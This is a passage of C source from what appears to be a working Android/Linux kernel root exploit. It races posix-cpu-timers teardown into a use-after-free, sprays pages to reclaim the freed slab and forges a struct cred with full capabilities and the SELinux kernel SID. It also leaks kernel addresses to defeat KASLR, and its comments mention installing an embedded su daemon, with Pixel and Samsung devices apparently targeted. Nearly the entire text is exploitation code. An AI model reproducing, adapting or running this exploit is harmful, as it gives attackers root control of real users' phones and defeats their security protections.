        payload = malloc((size_t)g_slab_size);
        if (!payload)
        {
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            return;
        }
        if (mode == 2)
        {
            /*
             * The posix-cpu-timers exit loop keeps deleting head->next and
             * timerqueue_del() first does head->next = rb_next(node).
             * rb_next() returns NULL only for an RB_EMPTY_NODE, i.e. when
             * the parent color equals the node address.  Therefore the
             * value rb_erase() writes into task->cred (the parent color)
             * has to be the node address itself, and the fake cred must be
             * overlaid on the stale node.  That takes the
             * WARN_ON_ONCE(RB_EMPTY_NODE) in timerqueue_del; calling it is
             * safe because the fake path pre-zeroes panic_on_warn.
             *
             * The rb_node overlays the first 0x18 bytes of struct cred:
             * on 6.1 that is usage|uid (dirty), gid|suid (target), and
             * sgid|euid (target); on 6.12 usage is 8 bytes, so it is usage
             * (A), uid/gid (rb_right/target) and suid/sgid (rb_left/target)
             * while euid/egid stay zero. The per-profile field offsets below
             * build the fake cred, and the repair plants in pixel_main.inc
             * zero the dirty id fields.
             */
            size_t blob = 0;
            const size_t cand_o1[] = {0x1f00, 0x1000, 0x1800, 0x800,
                                      0x100, 0x0};
            const size_t cand_o0[] = {0xf00, 0x800, 0x400, 0xc00,
                                      0x100, 0x0};
            const size_t *cand = g_slab_order == 0 ? cand_o0 : cand_o1;
            size_t ncand = sizeof(cand_o1) / sizeof(cand_o1[0]);
            int fit = 0;

            if ((unsigned long long)off + CRED_REQ > g_slab_size)
            {
                logf("[-] plant%d fake cred spills off=%#zx; retryable\n",
                     tag, off);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            for (size_t i = 0; i < ncand; i++)
            {
                size_t b = cand[i];

                if ((unsigned long long)b + 0x40 > g_slab_size)
                    continue;
                if (b < off + CRED_REQ && off < b + 0x40)
                    continue;
                blob = b;
                fit = 1;
                break;
            }
            if (!fit)
            {
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            {
                unsigned char *pc = payload + off;

                build_payload(payload, off, V + 0x78, target);
                /* The node fields at +0x00 and +0x10 are already set; fill
                 * in the rest of the fake cred around them with the profile's
                 * struct cred layout. */
                *(unsigned long long *)(pc + OFF_CRED_CAP_INHERITABLE) = FULLCAP;
                *(unsigned long long *)(pc + OFF_CRED_CAP_PERMITTED) = FULLCAP;
                *(unsigned long long *)(pc + OFF_CRED_CAP_EFFECTIVE) = FULLCAP;
                *(unsigned long long *)(pc + OFF_CRED_CAP_BSET) = FULLCAP;
                *(unsigned long long *)(pc + OFF_CRED_CAP_AMBIENT) = FULLCAP;
                *(unsigned long long *)(pc + OFF_CRED_SECURITY) = page + blob;
                *(unsigned long long *)(pc + OFF_CRED_USER) =
                    ROOT_USER_STATIC + g_slide;
                *(unsigned long long *)(pc + OFF_CRED_USER_NS) =
                    INIT_USER_NS_STATIC + g_slide;
                *(unsigned long long *)(pc + OFF_CRED_UCOUNTS) =
                    INIT_UCOUNTS_STATIC + g_slide;
                *(unsigned long long *)(pc + OFF_CRED_GROUP_INFO) =
                    INIT_GROUPS_STATIC + g_slide;
                *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF) =
                    SELINUX_SID_KERNEL;                    /* osid */
                *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF + 4) =
                    SELINUX_SID_KERNEL;                    /* sid */
                logf("[+] plant%d fake cred at=%#llx blob=%#zx "
                     "sec=%#llx\n", tag, V + 0x78, blob, page + blob);
            }
        }
        else if (mode == 4)
        {
            /*
             * Arbitrary "non-zero pointer" write: rb_erase writes
             * parent_color (= our page address, non-zero) into rb_left
             * (the target).  parent = parent_color & ~3 points into our
             * page, so the __rb_change_child side effect
             * (*(parent+8) = rb_left) lands inside the reclaimed page at a
             * harmless offset.
             */
            unsigned long long parent = mode4_parent(page, off);

            build_payload(payload, off, parent, target);
            logf("[+] plant%d arb write target=%#llx value=%#llx\n",
                 tag, target, parent);
        }
        else
        {
            build_payload(payload, off, 0, target);
        }
        slab_usage("pre-exec");
        logf("[+] plant%d V=%#llx fake=%#llx node=%#llx pfn=%#llx "
             "slab=%#llx slide=%#llx recs=%d slab_own=%d/%llu base=%#llx "
             "slab_order=%u\n",
             tag, V, V + 0x78, V + 0x78, pfn, slab_pfn, g_slide,
             nrec, slab_own, g_slab_size / TIMER_ALLOC, g_base,
             g_slab_order);
    }

    atomic_store(&g_burst, 0);
    atomic_store(&g_burst2, 0);
    atomic_store(&g_stop_spray, 0);
    {
        int per = (mode == 2 ? g_fpool_n : g_pool_n) / SPRAY_THREADS;

        for (int i = 0; i < SPRAY_THREADS; i++)
        {
            args[i].payload = payload;
            args[i].pool = (mode == 2) ? g_fpool : g_pool;
            args[i].pool_n = (mode == 2) ? g_fpool_n : g_pool_n;
            args[i].sock_first = i * per;
            args[i].sock_count = per;
            args[i].cpu = i % g_ncpus;
            args[i].idx = i;
            atomic_store(&g_spray_tids[i], -1);
            pthread_create(&th[i], NULL, spray_thread, &args[i]);
        }
    }
    /*
     * Release the race without spray CPU contention; V is already captured,
     * so the burst can start immediately after the zombie appears.
     */
    if (g_timer_go_w >= 0)
    {
        if (write(g_timer_go_w, "x", 1) != 1)
            logf("[-] timer go failed\n");
        close(g_timer_go_w);
        g_timer_go_w = -1;
    }

    siginfo_t si;
    if (wait_zombie(T, &si))
    {
        /*
         * The trigger never exited, so the exec/kill chain stalled and
         * timer-go was already written.  If the exec thread (etid) still
         * exists, de_thread() has not run: exec has not reached
         * posix_cpu_timers_exit(), the timers are still live and a normal
         * kill/reap will dequeue them through siglock, without touching a
         * stale node.  That makes the retry safe.
         */
        int exec_tid_alive = etid &&
                             syscall(SYS_tgkill, T, etid, 0) == 0;

        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        drain_spray(mode == 2);
        trace_stop();
        if (exec_tid_alive)
        {
            /*
             * Kill the stalled trigger to stop its helpers.  The node may
             * be stale if the exec teardown raced, so the reap is made safe
             * first (repair_zombie empties the timer queues), then the
             * trigger is reaped and no zombie is left behind.
             */
            kill(T, SIGKILL);
            logf("[-] plant%d no zombie (code=%d status=%d, etid=%d "
                 "still alive); killed, repairing+reaping\n",
                 tag, si.si_code, si.si_status, etid);
            repair_zombie(T, T_task, raw, tag);
            res->retry = 1;
            return;
        }
        logf("[-] plant%d no zombie (code=%d status=%d); repairing+reaping\n",
             tag, si.si_code, si.si_status);
        /* Kill first so no live timer can re-arm a queue leftmost while the
         * repair writes run; cleanup only happens at reap on this kernel. */
        kill(T, SIGKILL);
        repair_zombie(T, T_task, raw, tag);
        return;
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d\n",
         tag, T, etid, si.si_code, si.si_status);
    if (si.si_code != CLD_KILLED)
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        drain_spray(mode == 2);
        trace_stop();
        if (si.si_code == CLD_EXITED)
        {
            int st = 0;

            /* execve succeeded: no stale node, safe to reap and retry. */
            waitpid(T, &st, 0);
            logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            res->retry = 1;
            free(payload);
            return;
        }
        logf("[-] plant%d reap code=%d status=%d not SIGKILL; repairing+reaping\n",
             tag, si.si_code, si.si_status);
        repair_zombie(T, T_task, raw, tag);
        return;
    }
    /*
     * Order-1 reclaim only: android.hardwar consumes order-0 pages as soon as
     * V's slab splits, so an order-0 spray loses the race.  An order-1 frag
     * claims the whole freed slab before it ever splits.  Phase 1 must already
     * be spraying when the free happens (no free-detect delay), so keep both
     * phases running continuously.
     */
    atomic_store(&g_burst, 1);
    long t1 = now_ms();
    int hit = 0;

    while (!hit && now_ms() - t1 < 15000)
    {
        for (int cpu = 0; cpu < TRACE_CPUS && !hit; cpu++)
        {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

            if (m <= 0)
                continue;
            if (scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            {
                hit = 1;
                dump_victim_trace(slab_pfn);
            }
            else if (!free_seen &&
                     scan_page_free(raw, (size_t)m, slab_pfn))
            {
                free_seen = 1;
                logf("[+] plant%d victim free seen +%ldms\n",
                     tag, now_ms() - t1);
                /*
                 * Order-0 reclaim the instant V's page is freed, before the
                 * system processes (kmxservice/knox) grab it.  Zero-mode
                 * only: a pipe page carries a parent=0 node, and in mode 2
                 * that would NULL task->cred instead of installing the fake
                 * cred.
                 */
                if (mode != 2)
                {
                    if (g_slab_order == 0)
                        pipe_spray_page(payload);
                    else
                        pipe_spray((unsigned)((V + 0x78) & 0xfff), target);
                }
                atomic_store(&g_burst2, 1);
            }
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&g_stop_spray, 1);
    atomic_store(&g_burst2, 1);
    for (int i = 0; i < SPRAY_THREADS; i++)
        pthread_join(th[i], NULL);
    /*
     * Do NOT drain yet on the success path: the rb_erase write fires from
     * release_task() during waitpid(T) below, so the payload page at V+0x78
     * must stay allocated until then.
     */
    trace_stop();
    for (int cpu = 0; cpu < TRACE_CPUS && !hit; cpu++)
    {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

        if (m > 0 && scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            hit = 1;
    }
    logf("[+] plant%d free_seen=%d burst hit=%d after %ldms\n",
         tag, free_seen, hit, now_ms() - t1);
    dump_victim_trace(slab_pfn);
    if (!hit)
    {
        /*
         * The victim slab can stay in SLUB's partial list instead of
         * returning to the buddy allocator, so the spray never sees its
         * pfn.  Keep the zombie (the stale node is not erased while it is
         * unreaped) and let stage_write pick a new victim.
         */
        logf("[-] plant%d burst missed; repairing+reaping; retryable\n", tag);
        /* No erase will use this payload (the stale node is not the one the
         * repair touches), so reclaim the spray memory before the repair's
         * own plants run against empty pools. */
        drain_spray(mode == 2);
        repair_zombie(T, T_task, raw, tag);
        res->retry = 1;
        return;
    }

    usleep(1000);
    int st = 0, reaped = 0;

    /*
     * The trigger child is normally SIGKILLed by its killer helper once the
     * exec thread dies, which runs the task cleanup (the rb_erase write).
     * On this kernel that helper sometimes never sees the exec thread die, so
     * a blocking waitpid hangs the whole exploit and the stuck process
     * eventually panics the device.  Wait with a timeout instead and SIGKILL
     * the child ourselves if needed: SIGKILL still runs do_exit and thus the
     * cleanup_timerqueue write, while never hanging.
     */
    for (int i = 0; i < 300 && !reaped; i++)
    {
        pid_t rp = waitpid(T, &st, WNOHANG);

        if (rp == T)
        {
            reaped = 1;
            break;
        }
        if (rp < 0)
            break;
        usleep(10000);
    }
    if (!reaped)
    {
        kill(T, SIGKILL);
        waitpid(T, &st, 0);
    }
    logf("[+] plant%d reaped status=%#x (reaped=%d)\n", tag, st, reaped);
    /* The erase already fired inside release_task() above, so the payload
     * page is no longer needed: reclaim the spray memory. */
    if (mode != 2)
        drain_spray(0);
    res->A = V + 0x78;
    res->ok = 1;
    logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         mode == 2 ? "fake" : "zero", target);
    free(payload);
}

/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    const char *worker_mode,
                                    unsigned long long *task_out)
{
    for (int attempt = 0; attempt < 4; attempt++)
    {
        int go[2], st[2];
        pid_t p;
        long n;
        int c = 0, hello = 0, tc = 0;
        unsigned long long R = 0, site = 0, task = 0, task_site = 0;

        if (pipe(go) || pipe(st))
            return 0;
        /*
         * Start tracing before fork so copy_process()'s task_struct
         * allocation is in the buffer.  The exec cred allocation follows.
         */
        trace_start();
        p = fork();
        if (p == 0)
        {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                char *const av[] = {(char *)"/proc/self/exe", (char *)"wait",
                                    (char *)worker_mode, NULL};
                extern char **environ;

                /* Preserve CVE43499_ROOT_HELPER / RMG_* so the root worker can
                 * install the embedded su daemon and its app-uid grant. */
                execve("/proc/self/exe", av, environ);
            }
            _exit(127);
        }
        if (p < 0)
        {
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        usleep(50000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        if (n > 0)
        {
            c = scan_cred_allocs(raw, (size_t)n, (int)p, &site, &R);
            /*
             * Scan dup_task_struct's allocation independently (matched by
             * size only, no site filter) so its call site is a second and
             * third independent measurement of this boot's KASLR slide,
             * not one derived from the cred site.
             */
            tc = scan_task_allocs(raw, (size_t)n, getpid(), &task,
                                  &task_site, 0);
        }
        /*
         * Exactly one task_struct alloc is required (the fork's
         * dup_task_struct), but the cred scan may see more than one
         * prepare_creds: the exec installs the FIRST one via commit_creds
         * and later transient creds (do_faccessat's alloc/free) reuse that
         * same-sized slab.  scan_cred_allocs keeps the first, so accept
         * any count >= 1 and verify the first site against the slide.
         */
        if (R && task && c >= 1 && tc == 1)
        {
            unsigned long long slide_cred = site - CRED_SITE_STATIC;
            unsigned long long slide_task = task_site - TASK_SITE_STATIC;

            /*
             * Require all three allocation sites (timer, credential, task)
             * to resolve to the same KASLR slide before a root attempt is
             * allowed.  Any disagreement means a mis-scan and would write
             * through a wrong kernel address.
             */
            if (slide_in_range(slide_cred) && slide_in_range(slide_task) &&
                slide_cred == g_slide && slide_task == g_slide)
            {
                struct pollfd pf = {.fd = st[0], .events = POLLIN};

                if (poll(&pf, 1, 2000) > 0 &&
                    read(st[0], &hello, sizeof(hello)) == sizeof(hello) &&
                    hello == CHILD_HELLO)
                {
                    g_slide_set = 1;
                    logf("[cred] attempt=%d child=%d R=%#llx site_low=%#llx "
                         "recs=%d task=%#llx task_site_low=%#llx task_recs=%d "
                         "slide=%#llx (3 sites agree)\n",
                         attempt, p, R, site & 0x1fffff, c, task,
                         task_site & 0x1fffff, tc, g_slide);
                    *out_pid = p;
                    *out_go = go[1];
                    *out_st = st[0];
                    *task_out = task;
                    return R;
                }
            }
            else
            {
                logf("[cred] slides disagree: cred=%#llx task=%#llx "
                     "timer=%#llx\n",
                     slide_cred, slide_task, g_slide);
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d "
             "task=%#llx task_site=%#llx task_recs=%d failed\n",
             attempt, p, R, hello, c, task, task_site, tc);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

#include "pixel_main.inc"
